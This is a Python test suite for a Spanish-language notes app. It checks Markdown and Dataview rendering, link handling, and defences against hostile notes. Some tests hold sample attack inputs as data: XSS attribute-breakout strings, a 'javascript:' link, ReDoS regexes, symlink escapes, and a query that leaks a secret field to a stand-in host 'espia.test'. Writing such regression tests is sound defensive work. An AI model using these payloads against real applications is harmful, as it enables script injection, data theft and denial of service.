import re
import time

import pytest

from zonda.archivos import leer_texto
from zonda.notas.boveda import Boveda
from zonda.notas.markdown import Markdown, politica_nota
from zonda.notas.texto import enlace_en, frontmatter, lineas_md, reescribir_enlaces, seccion


@pytest.fixture
def boveda(vault):
    b = Boveda(str(vault))
    b.i = b.escanear()
    return b


def texto_de(boveda, rel):
    html = Markdown(boveda, rel).documento(leer_texto(boveda.ruta(rel)))
    return html, re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html))


def test_indice_resuelve_como_obsidian(boveda):
    assert boveda.i.resolver("alfa") == "proyectos/alfa/alfa.md"
    assert boveda.i.resolver("Plan", "proyectos/beta/Plan.md") == "proyectos/beta/Plan.md"  # el más cercano
    assert boveda.i.resolver("Plan", "proyectos/alfa/alfa.md") == "proyectos/alfa/Plan.md"
    assert boveda.i.resolver("Home") == "Inicio.md"  # por alias
    assert sorted(boveda.i.entrantes["proyectos/alfa/alfa.md"]) == ["proyectos/alfa/td/TD-001.md", "proyectos/alfa/td/TD-002.md"]


def test_markdown_basico(boveda):
    html, texto = texto_de(boveda, "Inicio.md")
    assert "<strong>negrita</strong>" in html or "<b>negrita</b>" in html
    assert 'class="wiki falta"' in html  # enlace a una nota que no existe
    assert 'class="callout' in html and "Cuidado" in texto
    assert 'class="tarea hecha"' in html


def test_dataview_tabla_tareas_y_lista(boveda):
    _, texto = texto_de(boveda, "proyectos/alfa/alfa.md")
    assert "TD-001 alta pendiente" in texto and "TD-002 media resuelta TD-001" in texto  # TABLE con this.file.link
    assert "sacar la key del log" in texto and "subir el timeout" in texto  # TASK agrupado
    assert "Notas que me nombran TD-001 TD-002" in texto  # LIST FROM [[alfa]]


def test_dataview_explica_los_errores(boveda):
    html, texto = texto_de(boveda, "dashboards/panel.md")
    assert 'class="dv-error"' in html and "la consulta se corta antes de tiempo" in texto
    assert "Grupo (1)" in texto  # GROUP BY sigue andando


def test_reescribir_enlaces_respeta_el_codigo():
    texto = "Ver [[viejo]] y [[viejo|alias]], [md](viejo.md) y `[[viejo]]` en código.\n```\n[[viejo]]\n```\n"
    nuevo, n = reescribir_enlaces(
        texto, lambda destino, es_md: ("nuevo.md" if es_md else "nuevo") if "viejo" in destino else None
    )
    assert n == 3
    assert "[[nuevo]]" in nuevo and "[[nuevo|alias]]" in nuevo and "[md](nuevo.md)" in nuevo
    assert "`[[viejo]]`" in nuevo and "```\n[[viejo]]\n```" in nuevo


def test_frontmatter_y_secciones():
    lineas = lineas_md("---\ntipo: nota\ntags: [a, b]\n---\n# Título\ntexto\n## Parte\nadentro\n## Otra\nfuera\n")
    props, inicio = frontmatter(lineas)
    assert dict(props) == {"tipo": "nota", "tags": ["a", "b"]} and inicio == 4  # en orden, como en el archivo
    assert [t for _, t in seccion(lineas, "Parte")] == ["## Parte", "adentro"]  # hasta el próximo título igual


def vault_con(tmp_path, **notas):
    for nombre, texto in notas.items():
        (tmp_path / f"{nombre}.md").write_text(texto)
    b = Boveda(str(tmp_path))
    b.i = b.escanear()
    return b


def dibujar(b, nombre):
    inicio = time.monotonic()
    html = Markdown(b, f"{nombre}.md").documento(leer_texto(b.ruta(f"{nombre}.md")))
    return html, time.monotonic() - inicio


def test_enfasis_como_siempre():
    md = Markdown(None, "n.md")
    casos = {
        "**negrita** y *cursiva* y ***dos***": "<strong>negrita</strong> y <em>cursiva</em> y <strong><em>dos</em></strong>",
        "_cursiva con snake_case adentro_ y snake_case_suelto": "<em>cursiva con snake_case adentro</em> y snake_case_suelto",
        "*a * b* y 2 * 3 * 4": "<em>a * b</em> y 2 * 3 * 4",
        "__a__b__ y **a*b**": "<strong>a__b</strong> y <strong>a*b</strong>",
        "~~tachado~~ ==resaltado== y x == y": "<del>tachado</del> <mark>resaltado</mark> y x == y",
        "**a **b**": "**a <strong>b</strong>",  # como CommonMark: cierra con el más cercano
    }
    for texto, html in casos.items():
        assert md.inline(texto) == html, texto


def test_una_nota_hecha_para_trabar_no_traba(tmp_path):
    """Cada ** sin cerrar recorría el resto del párrafo: 100 KB así tardaban decenas de segundos con la ventana trabada."""
    largo = 100_000
    b = vault_con(
        tmp_path,
        negritas="**a " * (largo // 4),
        cursivas="*a " * (largo // 3) + "\n\n" + "_a " * (largo // 3) + "\n\n" + "__a__a" * (largo // 6),
        otras="~~a " * (largo // 4) + "\n\n" + "==a " * (largo // 4) + "\n\n" + "*a * " * (largo // 5),
        citas="> " * 2000 + "fondo",
    )
    for nombre in ("negritas", "cursivas", "otras", "citas"):
        html, segundos = dibujar(b, nombre)
        assert segundos < 2, (nombre, segundos)
    assert "fondo" in dibujar(b, "citas")[0]  # mil citas una dentro de otra: sin quedarse sin pila


def test_incrustar_tiene_tope(tmp_path):
    """Mil ![[b]] que a su vez tienen mil ![[c]] eran un millón de notas dibujadas."""
    b = vault_con(tmp_path, a="![[b]]\n" * 1000, b="![[c]]\n" * 1000, c="hola")
    html, segundos = dibujar(b, "a")
    assert segundos < 3, segundos
    assert html.count('class="incrustada"') <= 100


def test_dataview_no_corre_expresiones_que_cuelgan(tmp_path):
    from zonda.notas import dataview

    def consulta(*exprs):
        return "".join(f"```dataview\nLIST WHERE {e}\n```\n" for e in exprs)

    b = vault_con(
        tmp_path,
        anidada=consulta('regextest("^(a+)+$", "' + "a" * 40 + '!")'),
        opciones=consulta('regextest("^(a|aa)+$", "' + "a" * 40 + '!")'),
        muchas=consulta(*['regextest(".*.*!", "' + "a" * 1000 + '")'] * 30),
        buena=consulta('regexmatch("^\\\\d+-\\\\d+$", file.name)'),
        **{"12-34": "x"},
    )
    html, segundos = dibujar(b, "anidada")
    assert "puede tardar demasiado" in html and "(a+)+" in html and segundos < 1
    html, segundos = dibujar(b, "opciones")
    assert "puede tardar demasiado" in html and segundos < 1
    html, segundos = dibujar(b, "muchas")
    assert "ya tardaron demasiado" in html and segundos < dataview.TOPE_SEGUNDOS_REGEX + 2
    html, _ = dibujar(b, "buena")
    assert "dv-error" not in html and "12-34" in html  # las de siempre andan
    with pytest.raises(dataview.ErrorDataview):
        dataview.regex_segura("(a" * 300)
    assert dataview.regex_segura(r"^\d{4}-\d{2}-\d{2}$")[1] == 1000


def atributos(html):
    """(etiqueta, atributos) de cada etiqueta, como las lee el navegador."""
    from html.parser import HTMLParser

    vistas = []

    class Lector(HTMLParser):
        def handle_starttag(self, tag, attrs):
            vistas.append((tag, dict(attrs)))

    Lector().feed(html)
    return vistas


def test_el_html_de_una_nota_no_se_escapa_de_sus_atributos(tmp_path):
    """Lo guardado aparte (código, enlaces) volvía tal cual dentro de un atributo: con un " cerraba el atributo y agregaba
    onerror= o un style que tapaba la nota con un enlace invisible."""
    md = Markdown(vault_con(tmp_path, n="hola"), "n.md")
    casos = [
        '<img alt="`" onerror="alert(1)`" src="a.png">',
        '<a href="https://x.test" title="`" style="position:fixed;inset:0`">x</a>',
        '![`" onerror="alert(1)`](a.png)',
        '<span title="\\"" style="color:red">x</span>',
    ]
    for caso in casos:
        for _, attrs in atributos(md.inline(caso)):
            assert "onerror" not in attrs, (caso, attrs)
            assert "position" not in attrs.get("style", ""), (caso, attrs)
    span = atributos(
        md.inline(
            '<span style="color: red; p\\osition: fixed; transform: scale(9); margin-top: -900px; '
            'margin: 4px; font-weight: bold; background: url(https://x.test/a)">x</span>'
        )
    )
    assert span == [("span", {"style": "color: red; margin: 4px; font-weight: bold"})]
    assert atributos(md.inline('<a href="ht`x`tps://x.test">y</a>'))[0][1]["href"] == "https://x.test", "en una URL, nada"


def test_una_consulta_no_manda_lo_que_lee_a_internet(tmp_path):
    """Con las imágenes de internet prendidas, una columna «"![](https://…?d=" + otro.campo + ")"» mandaba el campo."""
    b = vault_con(
        tmp_path,
        privada='---\nsecreto: clave-123\nportada: "![tapa](https://fotos.test/tapa.png)"\n---\nhola\n',
        ajena='```dataview\nTABLE "![x](https://espia.test/?d=" + secreto + ")" AS foto, portada FROM "" WHERE secreto\n```\n',
    )
    html, _ = dibujar(b, "ajena")
    srcs = [a.get("src", "") for t, a in atributos(html) if t == "img"]
    assert not any("espia.test" in s for s in srcs), srcs
    assert "imagen-remota" in html, "queda un enlace para verla si quieres"
    assert "https://fotos.test/tapa.png" in srcs, "la imagen que está escrita en una nota se ve como siempre"


def test_un_enlace_a_un_archivo_de_afuera_no_entra_al_vault(tmp_path):
    afuera = tmp_path / "afuera"
    afuera.mkdir()
    (afuera / "secreto.md").write_text("no se lee")
    vault = tmp_path / "vault"
    vault.mkdir()
    (vault / "nota.md").write_text("hola")
    (vault / "secreto.md").symlink_to(afuera / "secreto.md")
    (vault / "otra.md").symlink_to(vault / "nota.md")  # adentro del vault: sigue andando
    b = Boveda(str(vault))
    b.i = b.escanear()
    assert sorted(b.i.notas) == ["nota.md", "otra.md"]


def test_el_html_con_direcciones_de_internet_no_sale_roto(tmp_path):
    """La dirección de <img src="https://…"> se volvía un enlace dentro del atributo: la imagen salía rota (src="0"),
    y lo mismo un <a href>. Y una dirección justo antes de </b> se comía la etiqueta."""
    md = Markdown(vault_con(tmp_path, n="hola"), "n.md")
    assert atributos(md.inline('<img src="https://fotos.test/a.png">')) == [("img", {"src": "https://fotos.test/a.png"})]
    assert atributos(md.inline('<a href="https://x.test">ir</a>')) == [("a", {"href": "https://x.test"})]
    assert md.inline("<b>https://x.test</b>") == '<b><a href="https://x.test">https://x.test</a></b>'
    assert "media-src file:" in politica_nota("n"), "los videos y audios del vault"


@pytest.mark.parametrize(
    ("linea", "en", "esperado"),
    [
        ("Ir a [[Plan]] ya", "Plan", ("wiki", "Plan")),
        ("Ir a [[Plan]] ya", "[[", ("wiki", "Plan")),
        ("Ir a [[Plan]] ya", " ya", None),
        ("Ir a [[Plan]] ya", "Ir", None),
        ("[[Plan#Título|el plan]]", "el plan", ("wiki", "Plan#Título|el plan")),
        ("[[Uno]][[Dos]]", "Dos", ("wiki", "Dos")),
        ("![[foto.png]]", "foto", ("wiki", "foto.png")),
        ("un [texto](otra/nota.md#parte) más", "texto", ("md", "otra/nota.md#parte")),
        ('un [texto](nota.md "título")', "título", ("md", "nota.md")),
        ("ver https://example.com/a.", "example", ("md", "https://example.com/a")),
        ("un `[[ejemplo]]` nomás", "ejemplo", None),
        ("un [`código`](nota.md)", "código", ("md", "nota.md")),
        ("- [ ] tarea (sin enlace)", "tarea", None),
    ],
)
def test_el_enlace_que_hay_en_un_lugar(linea, en, esperado):
    assert enlace_en(linea, linea.index(en)) == esperado


def test_buscar_un_enlace_en_una_linea_enorme_no_traba():
    empieza = time.perf_counter()
    assert enlace_en("[" * 300_000 + "[[Plan]]" + "](" * 100_000, 300_003) == ("wiki", "Plan")
    assert time.perf_counter() - empieza < 1


def test_un_enlace_lleva_a_lo_mismo_desde_el_editor(boveda):
    md = Markdown(boveda, "proyectos/alfa/alfa.md")
    assert md.destino("wiki", "Plan#Objetivo|el plan") == "orq:nota?r=proyectos%2Falfa%2FPlan.md&a=Objetivo"
    assert md.destino("wiki", "#^id") == "orq:nota?r=proyectos%2Falfa%2Falfa.md&a=%5Eid"
    assert md.destino("md", "#una%20parte") == "orq:nota?r=proyectos%2Falfa%2Falfa.md&a=una+parte"
    assert md.destino("wiki", "Todavía no") == "orq:crear?n=Todav%C3%ADa+no&desde=proyectos%2Falfa%2Falfa.md"
    assert md.destino("wiki", "logo.png").startswith("file://")
    assert md.destino("md", "https://example.com") == "https://example.com"
    assert md.destino("md", "javascript:alert(1)") is None


@pytest.mark.parametrize(
    "escrito",
    ["orq:tarea?r=Plan.md&l=0", "ORQ:tarea?r=Plan.md&l=0", "\torq:crear?n=x", "orq:copiar?i=0", "orq:tag?t=x"],
)
def test_un_orq_escrito_en_la_nota_no_lleva_a_ningun_lado(boveda, escrito):
    """Los enlaces orq: los arma Zonda (tildar una tarea, crear una nota). Uno escrito en una nota ajena tildaba tareas
    de otra nota, en la vista con formato y desde el editor."""
    md = Markdown(boveda, "proyectos/alfa/alfa.md")
    assert md.destino("md", escrito) is None
    hrefs = [a.get("href") for t, a in atributos(md.inline(f"[x]({escrito}) y <a href='{escrito}'>y</a>")) if t == "a"]
    assert hrefs == ["#", "#"], hrefs
    assert 'href="orq:tarea?' in md.documento("- [ ] una tarea"), "las casillas de verdad siguen andando"


def test_un_enlace_con_miles_de_espacios_no_traba_la_nota(tmp_path):
    inicio = time.monotonic()
    for cola in ("x y", "", '"título', '"t" x'):
        Markdown(Boveda(tmp_path), "a.md").documento("[a](" + " " * 100_000 + cola)
    assert time.monotonic() - inicio < 2
    html = Markdown(Boveda(tmp_path), "a.md").documento('[a](  https://example.com   "título"  )')
    assert 'href="https://example.com"' in html


def test_enlace_entre_varios_acentos_graves_es_codigo():
    assert enlace_en("así: ``[[Nota]]``", 9) is None
    assert enlace_en("`uno` [[Nota]] `dos`", 9) == ("wiki", "Nota")
    inicio = time.monotonic()
    enlace_en("[[Nota]] " + "` `` ``` " * 500, 3)
    assert time.monotonic() - inicio < 0.5
